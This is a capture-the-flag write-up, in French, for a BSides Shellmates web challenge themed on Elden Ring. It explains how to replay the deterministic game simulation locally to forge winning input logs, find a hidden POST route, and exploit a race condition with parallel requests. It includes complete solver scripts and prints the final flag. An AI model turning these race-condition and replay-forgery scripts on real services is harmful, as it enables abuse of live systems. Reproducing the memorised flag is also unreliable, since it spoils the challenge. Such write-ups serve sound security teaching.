# Elden Lord: The Forge — web (id 113, dynamic)

> Arise now, ye Tarnished, ye dead who yet live.
> Win the iron too great to be called a sword in Caelid, wring a thief's forgotten oath
> from his silence, and fell the Fell Omen at Stormveil's gate. Forge the three fragments into one.

**Auteur :** al coach
**Service :** https://web-elden-lord.challenges.bsides.shellmates.club

L'application est un RPG web thématisé Elden Ring / Berserk. Après inscription et un prologue, on explore une carte (`/home`), un marchand (`/murkwater` : Patches), une forge (`/hewg`), le Roundtable (`/roundtable`) et un boss (`/margit`). L'objectif est de récupérer trois **fragments** (des mots en leetspeak) puis de les forger en un seul flag.

## Reconnaissance côté client

On crée un compte via `/register`, puis on passe `/prologue` ; `POST /api/prologue/complete` marque le prologue comme vu. Les pages et les scripts client révèlent les endpoints utiles :

- `/game/caelid-client.js` + `/game/caelid-sim.js` : la simulation Caelid ;
- `/api/patches/menu`, `/api/patches/line/<id>` : le dialogue de Patches ;
- `/api/hewg/hone` : la forge de l'épée ;
- `/api/margit/provoke`, `/api/margit/strike` : le combat de Margit ;
- `/api/roundtable/redeem` : l'échange des mots du Roundtable ;
- `/api/rune/submit` : la soumission de Great Runes (hors périmètre de ce flag).

## Caelid : jouer la simulation plutôt que le jeu

`/api/caelid/begin` renvoie un `runId` et un `seed`. Le serveur rejoue ensuite le fichier **`/game/caelid-sim.js`** (le même que le client) avec les entrées fournies à `/api/caelid/finish`. Le commentaire en tête du fichier le dit explicitement :

```js
// This file is the whole game *logic*. The browser runs it to play; the server
// runs the very same file to replay a submitted run and decide whether the
// Greatsword is earned.
```

La simulation est déterministe à partir du `seed` (PRNG mulberry32) et le client n'envoie que les boutons tenus à chaque tick (log RLE + hash d'état). On peut donc exécuter **le même module JS dans Node**, avec un avantage : on voit l'état interne `sim.atk` (temps du saut `leap`/`strike`, côté, etc.) au lieu de seulement entendre les grognements.

Les copies des scripts sont dans le dossier du challenge :

- `challenges/web/elden-lord-the-forge/caelid-sim.mjs` : copie du module serveur/client ;
- `challenges/web/elden-lord-the-forge/caelid_solve.mjs` : solveur local.

La stratégie de `caelid_solve.mjs` est la suivante :

- sprinter tant que l'endurance le permet ;
- quand une attaque est en cours, déclencher le roll pour que `s.roll` soit dans les i-frames au tick `strike` (on vise `strike - 8`, soit 7 ticks de roll au moment de l'impact), avec la direction `needed(kind, side)` (chien : roll à l'opposé ; corbeau : roll vers lui ; les feintes sont gérées automatiquement puisqu'on lit `a.strike`) ;
- au coffre, alterner `ACT` (rising edge) pour mâcher 18 fois avant la fin du timer ;
- au boss final, presser `ACT` au tick `leap + 4` pour que `strike - swing` soit dans la fenêtre `[8, 26]` (cleave).

Le serveur vérifie aussi que **le temps réel écoulé** est cohérent avec le nombre de ticks joués (60 Hz). La première tentative sans attendre a donné :

```json
{"ok":false,"error":"Time ran too fast in Caelid. The grace does not answer haste."}
```

Il suffit donc d'attendre `ticks / 60 + 2` secondes avant de poster `/api/caelid/finish` :

```json
{"ok":true,"ticks":2128,"hp":100,"firstTime":true,"fragment":1,"words":"dr4g0n_sl4y3r"}
```

Le premier fragment est donc **`dr4g0n_sl4y3r`**.

## L'oath de Patches

Patches, dans `/murkwater`, ment et se dérobe. `GET /api/patches/line/7` révèle un dialogue spécial avec trois questions (lore Berserk / Guts) :

```json
{
  "id": 7,
  "questions": [
    "The woman who lifted thee out of the mire, beneath the hanging tree. What name did she give thee?",
    "The mercenaries carried a name of thee to every battlefield. A blade as black as thy temper. What do they call thee?",
    "The knight's house had a saying. He whispered it to the very end. 'Thou who art born of death, art...' Finish it."
  ]
}
```

Le client n'utilise que `GET /api/patches/line/7`, mais un `OPTIONS` montre que la route accepte aussi **`POST`**. Le POST attend `{"answers": [...]}` (une requête vide renvoie l'indice `{"hint":"{ \"answers\": ? }"}`).

Les réponses attendues — le prologue VTT donne la troisième : *« Thou who art born of death, art chosen »* — sont :

1. `Guts`
2. `Black Swordsman`
3. `chosen`

```http
POST /api/patches/line/7
{"answers":["Guts","Black Swordsman","chosen"]}
```

Réponse :

```json
{
  "id": 7, "ok": true, "fragment": 2, "words": "b0rn_ch0s3n",
  "text": "... Take it anyway: a stone keeps ... The merchants of the Roundtable hold it now, and they will ask thee for a word before they part with it. These words."
}
```

Deuxième fragment : **`b0rn_ch0s3n`**.

## Roundtable et forge chez Hewg

La route `POST /api/roundtable/redeem` accepte `{"code": "<mot>"}` avec un cooldown d'environ 5 secondes entre deux requêtes (« The Husks are still listening to thy last word. »). On échange d'abord le premier mot :

```json
{"ok":true,"item":"Greatsword","again":false,"text":"The Twin Maiden Husks bow. The Greatsword is brought from the carriage, and laid in thy keeping."}
```

Après environ 6 secondes d'attente, on échange le second :

```json
{"ok":true,"item":"Ancient Dragon Smithing Stone","again":false,...}
```

Ensuite, `POST /api/hewg/hone` avec `{}` forge l'épée en `+25` et débloque Margit :

```json
{"ok":true,"honed":true,"text":"A dragon's stone. I've not struck one in an age... Plus twenty-five ... It wants blood, Tarnished, not an anvil. Bear it to the Fell Omen at Stormveil's gate..."}
```

La page `/margit` passe alors de `data-state="locked"` à `data-state="open"`.

## Margit et la course entre requêtes

Le commentaire de `/js/margit.js` explique la mécanique et la faille :

```
// This page is an HONEST duel: one provoke opens his guard for a single strike,
// and he is made whole the moment thou provokest again — so clicking fair, one
// blow at a time, never fells him. ...
// His guard yields only to blows that land FASTER than one opening should allow:
// the stagger is checked, then the blade bites, and nothing binds the two.
// Strike him in parallel and every blow in that one breath lands.
```

Expérimentalement :

- `POST /api/margit/provoke` remet les PV à 500 et passe `staggered: true` ;
- un `POST /api/margit/strike` inflige 180 dégâts puis repasse `staggered: false` ;
- re-provoquer remet les PV à 500.

Il faut donc envoyer **plusieurs strikes en parallèle** juste après un `provoke`, pendant que la garde est encore considérée ouverte par les handlers concurrents. On utilise 12 threads synchronisés par une `Barrier` :

```python
r = s.post(BASE + "/api/margit/provoke", json={})
# ... 12 threads font POST /api/margit/strike simultanément ...
```

Plusieurs requêtes voient encore `staggered=true` et appliquent leurs dégâts ; l'une renvoie :

```json
{"ok":true,"done":true,"won":true,"hp":0,"fragment":3,"words":"f3ll_0m3n","text":"Whoever bears this sword, know that it was not forged for thee alone. The last of what was promised is written here: the note, gone sticky and red, falls open in thy hand."}
```

Troisième fragment : **`f3ll_0m3n`**.

## Assembler les trois fragments

Le profil (`/profile`, section « Fragments of the Forge ») affiche les trois fragments dans l'ordre :

| Fragment | Source | Mots |
|---|---|---|
| I | The carriage in Caelid | `dr4g0n_sl4y3r` |
| II | Patches, keeping an oath | `b0rn_ch0s3n` |
| III | The note, opened on Margit at Stormveil | `f3ll_0m3n` |

L'énoncé demande de « forger les trois fragments en un seul » : on les concatène dans l'ordre I → II → III avec `_` comme séparateur, au format standard `shellmates{...}` :

```
shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}
```

## Le script de résolution complet

Le script principal `challenges/web/elden-lord-the-forge/solve.py` enchaîne toutes les étapes : inscription, prologue, Caelid avec l'attente du temps réel, oath de Patches, redeem des deux codes, hone, puis race condition sur Margit.

```python
#!/usr/bin/env python3
"""Elden Lord: The Forge (id 113) — solveur complet.

Deroulement :
  1. Inscription + prologue (POST /api/prologue/complete).
  2. Caelid : /api/caelid/begin donne un seed ; caelid-sim.mjs est le code de
     simulation exact utilise par le serveur. On calcule une sequence d'entrees
     gagnante localement (caelid_solve.mjs), on attend la duree reelle du run
     (le serveur verifie que le temps ne s'ecoule pas trop vite), puis on poste
     /api/caelid/finish avec runId/log/hash => fragment I "dr4g0n_sl4y3r".
  3. Patches : POST /api/patches/line/7 avec les 3 reponses
     ["Guts", "Black Swordsman", "chosen"] => fragment II "b0rn_ch0s3n".
  4. Redeem des deux codes aux Twin Maiden Husks (avec le cooldown de ~5s),
     puis forge du Greatsword chez Hewg (/api/hewg/hone).
  5. Margit : /api/margit/provoke ouvre sa garde, puis on envoie des
     /api/margit/strike en parallele (race condition : la garde est testee puis
     les degats appliques sans transaction) => fragment III "f3ll_0m3n".
  6. Assemblage des trois fragments : shellmates{...} (joints par "_" dans
     l'ordre I, II, III).
"""
import json, os, re, secrets, subprocess, sys, threading, time
import requests, urllib3
urllib3.disable_warnings()

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = sys.argv[1] if len(sys.argv) > 1 else "https://web-elden-lord.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})

def req(method, path, **kw):
    last = None
    for i in range(20):
        try:
            return s.request(method, BASE + path, timeout=20, **kw)
        except Exception as e:
            last = e; time.sleep(0.25 * (i + 1))
    raise last

# 1. Compte + prologue
u = "tarn" + secrets.token_hex(3); pw = "Password123"; em = u + "@x.com"
r = req("POST", "/register", data={"username": u, "email": em, "password": pw})
print("[*] register:", r.status_code, r.text[:100])
r = req("POST", "/api/prologue/complete", json={})
print("[*] prologue:", r.status_code, r.text[:150])

# 2. Caelid
r = req("POST", "/api/caelid/begin", json={})
print("[*] caelid begin:", r.status_code, r.text[:200])
b = r.json(); seed = b["seed"]; run_id = b["runId"]
sol = json.loads(subprocess.check_output(["node", os.path.join(HERE, "caelid_solve.mjs"), str(seed)]).decode())
print(f"[*] run calcule: status={sol['status']} ticks={sol['ticks']} hash={sol['hash']}")
time.sleep(sol["ticks"] / 60.0 + 2.0)
r = req("POST", "/api/caelid/finish", json={"runId": run_id, "log": sol["log"], "hash": sol["hash"]})
print("[*] caelid finish:", r.status_code, r.text)
cj = r.json(); assert cj.get("ok"), cj
frag1 = cj["words"]

# 3. Oath de Patches via POST sur /api/patches/line/7
r = req("POST", "/api/patches/line/7", json={"answers": ["Guts", "Black Swordsman", "chosen"]})
print("[*] patches oath:", r.status_code, r.text)
oj = r.json(); assert oj.get("ok"), oj
frag2 = oj["words"]

# 4. Redeem des mots puis hone
for code, wait in ((frag1, 0), (frag2, 6)):
    if wait: time.sleep(wait)
    r = req("POST", "/api/roundtable/redeem", json={"code": code})
    print("[*] redeem", code, ":", r.status_code, r.text)
time.sleep(6)
r = req("POST", "/api/hewg/hone", json={})
print("[*] hone:", r.status_code, r.text[:200])

# 5. Margit : race condition strike en parallele apres provoke
r = req("POST", "/api/margit/provoke", json={})
print("[*] provoke:", r.status_code, r.text)
cookies = s.cookies.get_dict()
N = 12; barrier = threading.Barrier(N); results = []
def hit(i):
    ss = requests.Session(); ss.verify = False; ss.headers.update({"Connection": "close"})
    barrier.wait()
    try:
        rr = ss.post(BASE + "/api/margit/strike", json={}, cookies=cookies, timeout=15)
        results.append((i, rr.status_code, rr.text))
    except Exception as e:
        results.append((i, "ERR", repr(e)))
ts = [threading.Thread(target=hit, args=(i,)) for i in range(N)]
for t in ts: t.start()
for t in ts: t.join()
frag3 = None
for i, code, txt in sorted(results):
    print("[*] strike", i, code, txt[:160])
    try:
        j = json.loads(txt)
        if j.get("words"): frag3 = j["words"]
    except Exception:
        pass
assert frag3, "Margit n'est pas tombe"
print("[+] fragments:", frag1, frag2, frag3)
flag = "shellmates{" + "_".join([frag1, frag2, frag3]) + "}"
print("[+] FLAG (assemblage des 3 fragments):", flag)
open(os.path.join(HERE, "forge_flag.txt"), "w").write(flag + "\n")
```

Le solveur local de Caelid, `challenges/web/elden-lord-the-forge/caelid_solve.mjs`, importe le module de simulation et produit un JSON contenant `status`, `ticks`, `hash` et `log` encodé :

```javascript
import * as G from './caelid-sim.mjs';
const { IN, T } = G;

function solve(seed) {
  const s = G.createSim(seed);
  const inputs = new Uint8Array(G.MAX_TICKS + 8);
  let n = 0;
  let prev = 0;
  let didDodge = false;
  while (s.status === 'play' && n < G.MAX_TICKS) {
    let input = 0;
    const pressed = (bits) => bits & ~prev;
    if (s.phase === 'hunt') {
      if (s.atk) {
        // schedule roll so it resolves with ~7 ticks of roll elapsed
        if (!didDodge && s.atk.kind !== 'final' && s.atk.t === s.atk.strike - 8 && s.roll < 0 && s.st >= 1) {
          const want = G.needed(s.atk.kind, s.atk.side);
          input = IN.DODGE | (want < 0 ? IN.LEFT : IN.RIGHT);
          didDodge = true;
        } else {
          if (s.st > 45) input |= IN.SPRINT;
        }
      } else {
        if (s.st > 45 && s.stage < T.STAGES) input |= IN.SPRINT;
      }
    } else if (s.phase === 'chest') {
      // alternate ACT so each press is a rising edge
      if (s.chestRest <= 0 && (s.mash % 2 === 0 ? (prev & IN.ACT) === 0 : true)) {
        // simpler: toggle ACT based on prev
        input = (prev & IN.ACT) ? 0 : IN.ACT;
      } else {
        input = (prev & IN.ACT) ? 0 : IN.ACT;
      }
    } else if (s.phase === 'sword') {
      input = 0;
    } else if (s.phase === 'final') {
      if (s.atk) {
        if (s.atk.swing < 0 && s.atk.t === s.atk.leap + 4) {
          input = IN.ACT;
        }
      }
    }
    if (!(input & IN.DODGE)) didDodge = false;
    inputs[n++] = input;
    const prevPhase = s.phase;
    G.step(s, input);
    // reset didDodge after roll input used
    if (input & IN.DODGE) didDodge = true;
    prev = input;
  }
  return { s, inputs, n };
}
const seed = Number(process.argv[2] || 12345) >>> 0;
const { s, inputs, n } = solve(seed);
console.log(JSON.stringify({ seed, status: s.status, cause: s.cause, ticks: s.tick, n, hp: s.hp, phase: s.phase, hash: G.stateHash(s), log: G.encodeInputs(inputs, n) }));
```

Enfin, la copie du module de simulation utilisée par le solveur, `challenges/web/elden-lord-the-forge/caelid-sim.mjs`, contient toute la logique déterministe (tick à 60 Hz, mulberry32, gestion des attaques, du coffre, du boss final et encodage du log d'entrées) :

```javascript
// Caelid — the hunt for the Greatsword.
//
// This file is the whole game *logic*. The browser runs it to play; the server
// runs the very same file to replay a submitted run and decide whether the
// Greatsword is earned. The client only ever sends the buttons it held on each
// tick; the outcome is recomputed server-side from a seed the server chose.
//
// Determinism rules for everything in this file:
//   no Math.random / Date / DOM, no transcendental Math functions.
//   Only + - * /, comparisons, Math.floor/round/min/max/imul. These are
//   bit-identical in every JS engine, so a run played in Firefox replays
//   exactly in Node.
//
// The hunt, in short:
//   SPRINT to cover ground toward the carriage; it costs stamina.
//   The pack closes in whenever you are not sprinting. LOOK back to see how far.
//   A dog lunges from one side: roll AWAY from it.
//   A crow dives from one side: roll INTO it.
//   Every clean dodge carries you to the next stretch of road.
//   At the chest you have moments to tear it open before the pack lands.
//   Too slow, and the pack bites (a hound's bite, not death) and falls back;
//   the count resets and the lock must be torn anew. The bite kills only if it
//   takes the last of your health.
//   Then one dog remains, and now you have the iron to answer it.

export const TICK_HZ = 60;
export const MAX_TICKS = TICK_HZ * 300;

export const IN = { LEFT: 1, RIGHT: 2, DODGE: 4, SPRINT: 8, LOOK: 16, ACT: 32, FLASK: 64 };
export const IN_MASK = 127;

export const T = {
  HP: 100, ST: 100,
  STAGES: 8, STAGE_LEN: 360,
  SPRINT_GAIN: 0.55, WALK_GAIN: 0.14, LOOK_GAIN: 0.07,
  SPRINT_COST: 0.32, ST_REGEN: 0.55, ST_DELAY: 24, EXHAUST_UNTIL: 30, ROLL_COST: 22,
  GAP_START: 50, GAP_MAX: 100, GAP_WALK: 0.30, GAP_SPRINT: 0.10,
  ROLL_T: 28, IF0: 2, IF1: 14,                 // i-frames: 13 ticks (~0.22s)
  // An attack: a growl (or caw) of random length you only HEAR, from one side;
  // then the LEAP, LEAP ticks long, when it shows itself. Roll during the leap.
  // A feint huffs where the leap would have been, and leaps later.
  LEAP: 20,
  DOG_PRE: [[42, 84], [26, 60]],               // [min, max] growl ticks, stage 0 -> last
  CROW_PRE: [[48, 90], [32, 66]],
  FEINT: [18, 34],
  CROW_EVERY: [260, 160],
  FEINT_CHANCE: [0, 0, 0.25, 0.3, 0.35, 0.4, 0.45, 0.5],
  DOG_DMG: 40, CROW_DMG: 34, FINAL_DMG: 45,
  QUIET: 34,
  FLASKS: 1, FLASK_T: 50, FLASK_AT: 30, HEAL: 45,
  CHEST_T: 160, MASH_NEED: 18, CHEST_REST: 45,  // too slow at the lock: the pack bites (a hound's bite), falls back, and the lock must be torn anew
  SWORD_SHOW: 150,
  FINAL_PRE: [50, 90], STRIKE_EARLY: 26, STRIKE_LATE: 8,
};

// ------------------------------------------------------------ primitives --
function rand(s) { // mulberry32, state lives on the sim
  s.rng = (s.rng + 0x6D2B79F5) | 0;
  let t = s.rng;
  t = Math.imul(t ^ (t >>> 15), t | 1);
  t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
  return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
}
const lerpStage = (s, pair) => Math.round(pair[0] + (pair[1] - pair[0]) * Math.min(s.stage, T.STAGES - 1) / (T.STAGES - 1));
const between = (s, lo, hi) => lo + Math.floor(rand(s) * (hi - lo + 1));
const preFor = (s, ranges) => between(s, lerpStage(s, [ranges[0][0], ranges[1][0]]), lerpStage(s, [ranges[0][1], ranges[1][1]]));
const pickSide = (s) => (rand(s) < 0.5 ? -1 : 1);

export function createSim(seed) {
  const s = {
    seed: seed >>> 0, rng: seed | 0, tick: 0, status: 'play', cause: null,
    prevIn: 0, events: [],
    phase: 'hunt', stage: 0, prog: 0, gap: T.GAP_START,
    hp: T.HP, st: T.ST, stIdle: 0, exhausted: false, sprinting: false, looking: false,
    flasks: T.FLASKS, drink: -1,
    roll: -1, rollDir: 0, rollWeak: false,
    atk: null, quiet: 90, crowCd: 0,
    phaseT: 0, mash: 0, finalTries: 0, chestRest: 0, chestTries: 0,
    dodges: 0, hits: 0,
  };
  s.crowCd = 260 + Math.floor(rand(s) * 140);
  return s;
}

// What an attack demands: away from a dog, into a crow, either way from a charge.
export function needed(kind, fromSide) {
  if (kind === 'dog') return -fromSide;
  if (kind === 'crow') return fromSide;
  return 0;
}

function startAttack(s, kind) {
  const sd = kind === 'final' ? 0 : pickSide(s);
  const fc = T.FEINT_CHANCE[Math.min(s.stage, T.STAGES - 1)];
  let pre, feint = 0;
  if (kind === 'dog') {
    pre = preFor(s, T.DOG_PRE);
    if (rand(s) < fc) feint = between(s, T.FEINT[0], T.FEINT[1]);
  } else if (kind === 'crow') {
    pre = preFor(s, T.CROW_PRE);
    if (rand(s) < fc * 0.6) feint = between(s, T.FEINT[0], T.FEINT[1]);
  } else {
    pre = between(s, T.FINAL_PRE[0], T.FINAL_PRE[1]);
    if (s.finalTries > 0 && rand(s) < 0.5) feint = between(s, T.FEINT[0], T.FEINT[1]);
  }
  const leap = pre + feint;
  s.atk = { kind, side: sd, t: 0, pre, feint, leap, strike: leap + T.LEAP, swing: -1, variant: Math.floor(rand(s) * 4) };
  s.events.push({ t: 'tell', kind, side: sd });
}

function tickAttack(s) {
  const a = s.atk;
  a.t++;
  if (a.feint && a.t === a.pre) s.events.push({ t: 'feint', kind: a.kind, side: a.side });
  if (a.t === a.leap) s.events.push({ t: 'leap', kind: a.kind, side: a.side });
  if (a.t >= a.strike) resolveStrike(s);
}

function hurt(s, dmg, src) {
  s.hp -= dmg;
  s.hits++;
  if (s.drink >= 0 && s.drink < T.FLASK_AT) s.drink = -1; // the flask spills
  s.events.push({ t: 'hurt', src, dmg });
  if (s.hp <= 0) die(s, src);
}

function die(s, cause) {
  s.hp = 0;
  s.status = 'dead';
  s.cause = cause;
  s.events.push({ t: 'death', cause });
}

function resolveStrike(s) {
  const a = s.atk;
  const want = needed(a.kind, a.side);
  let ok = false, why = 'none';
  if (a.kind === 'final' && a.swing >= 0) {
    const lead = a.strike - a.swing;
    if (lead <= T.STRIKE_EARLY && lead >= T.STRIKE_LATE) { ok = true; why = 'cleave'; }
    else why = lead > T.STRIKE_EARLY ? 'early' : 'late';
  }
  if (!ok && s.roll >= 0) {
    if (s.rollWeak) why = 'stamina';
    else if (s.roll > T.IF1) why = 'early';
    else if (s.roll < T.IF0) why = 'late';
    else if (s.rollDir === 0 || (want !== 0 && s.rollDir !== want)) why = 'wrong';
    else { ok = true; why = 'dodge'; }
  }
  s.events.push({ t: 'strike', kind: a.kind, side: a.side, ok, why });
  s.atk = null;
  s.quiet = T.QUIET;

  if (a.kind === 'final') {
    if (why === 'cleave') { s.status = 'won'; s.events.push({ t: 'won' }); return; }
    if (!ok) hurt(s, T.FINAL_DMG, 'alpha');
    s.finalTries++;
    s.quiet = 50;
    return;
  }
  if (ok) {
    s.dodges++;
    // the dodge carries you down the road
    s.prog = Math.max(s.prog, (s.stage + 1) * T.STAGE_LEN);
  } else {
    hurt(s, a.kind === 'dog' ? T.DOG_DMG : T.CROW_DMG, a.kind);
  }
  if (a.kind === 'dog') s.gap = 22 + Math.floor(rand(s) * 30);
  else s.crowCd = lerpStage(s, T.CROW_EVERY) + Math.floor(rand(s) * 150);
}

// ----------------------------------------------------------------- step --
export function step(s, input) {
  s.events.length = 0;
  if (s.status !== 'play') return s;
  input &= IN_MASK;
  const pressed = input & ~s.prevIn;
  s.prevIn = input;
  s.phaseT++;

  // the roll
  if (s.roll >= 0) { s.roll++; if (s.roll >= T.ROLL_T) s.roll = -1; }
  const dir = (input & IN.LEFT) && !(input & IN.RIGHT) ? -1 : (input & IN.RIGHT) && !(input & IN.LEFT) ? 1 : 0;
  if ((pressed & IN.DODGE) && s.roll < 0 && s.drink < 0 && (s.phase === 'hunt' || s.phase === 'final')) {
    s.roll = 0;
    s.rollDir = dir;
    s.rollWeak = s.st < 1;
    s.st = Math.max(0, s.st - T.ROLL_COST);
    s.stIdle = T.ST_DELAY;
    s.events.push({ t: 'roll', dir, weak: s.rollWeak });
  }

  // the flask
  if (s.drink >= 0) {
    s.drink++;
    if (s.drink === T.FLASK_AT) { s.hp = Math.min(T.HP, s.hp + T.HEAL); s.events.push({ t: 'heal' }); }
    if (s.drink >= T.FLASK_T) s.drink = -1;
  } else if ((pressed & IN.FLASK) && s.flasks > 0 && s.roll < 0 && (s.phase === 'hunt' || s.phase === 'final')) {
    s.flasks--;
    s.drink = 0;
    s.events.push({ t: 'flask' });
  }

  if (s.phase === 'hunt') hunt(s, input);
  else if (s.phase === 'chest') chest(s, pressed);
  else if (s.phase === 'sword') {
    if (s.phaseT >= T.SWORD_SHOW) { s.phase = 'final'; s.phaseT = 0; s.quiet = 40; s.events.push({ t: 'final' }); }
  } else if (s.phase === 'final') final(s, pressed);

  s.tick++;
  if (s.status === 'play' && s.tick >= MAX_TICKS) die(s, 'night');
  return s;
}

function hunt(s, input) {
  s.looking = !!(input & IN.LOOK);
  const wantSprint = (input & IN.SPRINT) && !s.looking && s.roll < 0 && s.drink < 0;
  s.sprinting = false;
  if (wantSprint && s.st > 0 && !s.exhausted) {
    s.sprinting = true;
    s.st -= T.SPRINT_COST;
    s.stIdle = T.ST_DELAY;
    if (s.st <= 0) { s.st = 0; s.exhausted = true; s.events.push({ t: 'exhausted' }); }
  }
  if (s.stIdle > 0) s.stIdle--;
  else if (s.st < T.ST) s.st = Math.min(T.ST, s.st + T.ST_REGEN);
  if (s.exhausted && s.st >= T.EXHAUST_UNTIL) s.exhausted = false;

  s.prog += s.sprinting ? T.SPRINT_GAIN : (s.looking ? T.LOOK_GAIN : T.WALK_GAIN);
  if (!s.atk && s.quiet === 0) s.gap = Math.max(0, s.gap - (s.sprinting ? T.GAP_SPRINT : T.GAP_WALK));

  while (s.stage < T.STAGES && s.prog >= (s.stage + 1) * T.STAGE_LEN) {
    s.stage++;
    s.events.push({ t: 'stage', stage: s.stage });
  }

  if (s.atk) {
    tickAttack(s);
  } else if (s.quiet > 0) {
    s.quiet--;
  } else if (s.stage >= T.STAGES) {
    s.phase = 'chest'; s.phaseT = 0; s.mash = 0;
    s.roll = -1; s.drink = -1;
    s.events.push({ t: 'chest' });
  } else if (s.gap <= 0) {
    startAttack(s, 'dog');
  } else if (--s.crowCd <= 0) {
    startAttack(s, 'crow');
  }
}

function chest(s, pressed) {
  if (s.chestRest > 0) {          // the pack has bitten and fallen back; presses here do not count
    if (--s.chestRest === 0) {
      s.phaseT = 0; s.mash = 0;
      s.events.push({ t: 'chestAgain', tries: s.chestTries });
    }
    return;
  }
  if (pressed & IN.ACT) {
    s.mash++;
    s.events.push({ t: 'mash', n: s.mash });
    if (s.mash >= T.MASH_NEED) {
      s.phase = 'sword'; s.phaseT = 0;
      s.events.push({ t: 'sword' });
      return;
    }
  }
  if (s.phaseT >= T.CHEST_T) {
    s.events.push({ t: 'strike', kind: 'pack', side: 0, ok: false, why: 'slow' });
    s.chestTries++;
    hurt(s, T.DOG_DMG, 'pack');   // not a death sentence: the same bite as any hound's
    if (s.status === 'play') s.chestRest = T.CHEST_REST;
  }
}

function final(s, pressed) {
  if (s.atk) {
    if ((pressed & IN.ACT) && s.atk.swing < 0 && s.roll < 0 && s.drink < 0) {
      s.atk.swing = s.atk.t + 1;
      s.events.push({ t: 'swing' });
    }
    tickAttack(s);
  } else if (s.quiet > 0) {
    s.quiet--;
  } else {
    startAttack(s, 'final');
  }
}

// ------------------------------------------------------------- verifying --
export function stateHash(s) {
  const q = (v) => Math.round(v * 64);
  const parts = [s.tick, s.status, s.phase, s.stage, q(s.prog), q(s.gap), q(s.hp), q(s.st), s.mash, s.chestRest, s.chestTries, s.dodges, s.hits, s.rng];
  const str = parts.join(',');
  let h = 0x811c9dc5;
  for (let i = 0; i < str.length; i++) { h ^= str.charCodeAt(i); h = Math.imul(h, 0x01000193) >>> 0; }
  return h.toString(16).padStart(8, '0');
}

export function replay(seed, inputs) {
  const s = createSim(seed);
  const n = Math.min(inputs.length, MAX_TICKS);
  for (let i = 0; i < n && s.status === 'play'; i++) step(s, inputs[i]);
  return {
    status: s.status, ticks: s.tick, cause: s.cause, phase: s.phase,
    hp: Math.max(0, Math.round(s.hp)), hash: stateHash(s),
  };
}

// ------------------------------------------------- input log (RLE+varint) --
function pushVar(out, v) {
  while (v >= 128) { out.push((v & 127) | 128); v = Math.floor(v / 128); }
  out.push(v);
}

export function encodeInputs(inputs, n = inputs.length) {
  const out = [];
  pushVar(out, n);
  let i = 0;
  while (i < n) {
    const v = inputs[i] & IN_MASK;
    let run = 1;
    while (i + run < n && (inputs[i + run] & IN_MASK) === v) run++;
    pushVar(out, v); pushVar(out, run);
    i += run;
  }
  let bin = '';
  for (let k = 0; k < out.length; k++) bin += String.fromCharCode(out[k]);
  return btoa(bin);
}

export function decodeInputs(b64) {
  if (typeof b64 !== 'string' || b64.length > 200000 || !/^[A-Za-z0-9+/]*={0,2}$/.test(b64)) throw new Error('bad log');
  const bin = atob(b64);
  let pos = 0;
  const readVar = () => {
    let v = 0, mul = 1;
    for (let k = 0; k < 4; k++) {
      if (pos >= bin.length) throw new Error('truncated');
      const b = bin.charCodeAt(pos++);
      v += (b & 127) * mul;
      if (b < 128) return v;
      mul *= 128;
    }
    throw new Error('varint');
  };
  const n = readVar();
  if (n < 1 || n > MAX_TICKS) throw new Error('length');
  const out = new Uint8Array(n);
  let i = 0;
  while (i < n) {
    const v = readVar(), run = readVar();
    if (v > IN_MASK || run < 1 || i + run > n) throw new Error('run');
    out.fill(v, i, i + run);
    i += run;
  }
  if (pos !== bin.length) throw new Error('trailing');
  return out;
}
```

## Le flag

```text
shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}
```
